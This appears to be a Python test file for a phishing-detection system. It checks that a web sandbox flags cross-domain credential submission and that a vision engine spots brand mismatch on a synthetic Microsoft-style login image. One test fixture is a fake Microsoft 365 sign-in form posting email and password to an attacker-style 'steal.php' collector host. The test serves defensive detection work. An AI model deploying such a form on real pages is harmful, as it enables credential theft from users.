from __future__ import annotations

import asyncio
import io

from PIL import Image, ImageDraw

from app.services.vision_engine import get_vision_engine
from app.services.web_sandbox import run_web_sandbox


def _make_synthetic_login_png(brand_rgb: tuple[int, int, int] = (0, 120, 212)) -> bytes:
    img = Image.new("RGB", (1280, 800), (242, 244, 247))
    draw = ImageDraw.Draw(img)
    # Login card
    draw.rectangle((380, 150, 900, 650), fill=(255, 255, 255), outline=(210, 214, 220), width=2)
    # Brand logo cluster at top of card
    draw.rectangle((480, 180, 540, 240), fill=(242, 80, 34))
    draw.rectangle((545, 180, 605, 240), fill=(127, 186, 0))
    draw.rectangle((480, 245, 540, 305), fill=(0, 164, 239))
    draw.rectangle((545, 245, 605, 305), fill=(255, 185, 0))
    # Password input box
    draw.rectangle((430, 380, 850, 440), fill=(250, 250, 250), outline=(140, 140, 140), width=2)
    # CTA submit button
    draw.rectangle((430, 490, 850, 550), fill=brand_rgb)
    buf = io.BytesIO()
    img.save(buf, format="PNG")
    return buf.getvalue()


def test_credential_flow_inspector_external_form_action(test_env):
    html = (
        "<html><head><title>Microsoft 365 Sign in</title></head><body>"
        '<form action="http://collector-node.ru/steal.php" method="POST">'
        '<input type="email" name="user" placeholder="Email"/>'
        '<input type="password" name="passwd" placeholder="Password"/>'
        '<button type="submit">Sign in</button>'
        "</form></body></html>"
    )
    web_res, _ = asyncio.run(
        run_web_sandbox(
            target_url="http://login-microsoft-portal.xyz/auth.php",
            html_content=html,
            claimed_brand="Microsoft",
            enable_live_capture=False,
        )
    )
    assert web_res.capture_status == "STATIC_HTML"
    assert web_res.is_credential_requiring_page is True
    assert web_res.external_credential_submission is True
    assert "http://collector-node.ru/steal.php" in web_res.external_submission_targets
    assert web_res.forms[0].is_cross_domain_submission is True
    assert web_res.forms[0].diverges_from_brand_domain is True


def test_vision_engine_brand_mismatch_and_annotated_overlay(test_env):
    png_bytes = _make_synthetic_login_png()
    engine = get_vision_engine()
    res = engine.analyze(
        image_bytes=png_bytes,
        landing_url="http://login-microsoft-portal.xyz/auth.php",
        page_title="Microsoft 365 Sign in",
        dom_has_crp=True,
    )
    assert res.present is True
    assert res.detected_primary_brand == "Microsoft"
    assert res.detected_brand_confidence >= 0.70
    assert res.visual_crp_detected is True
    assert res.brand_domain_mismatch is True
    assert res.annotated_screenshot_id is not None
    assert res.annotated_screenshot_path is not None
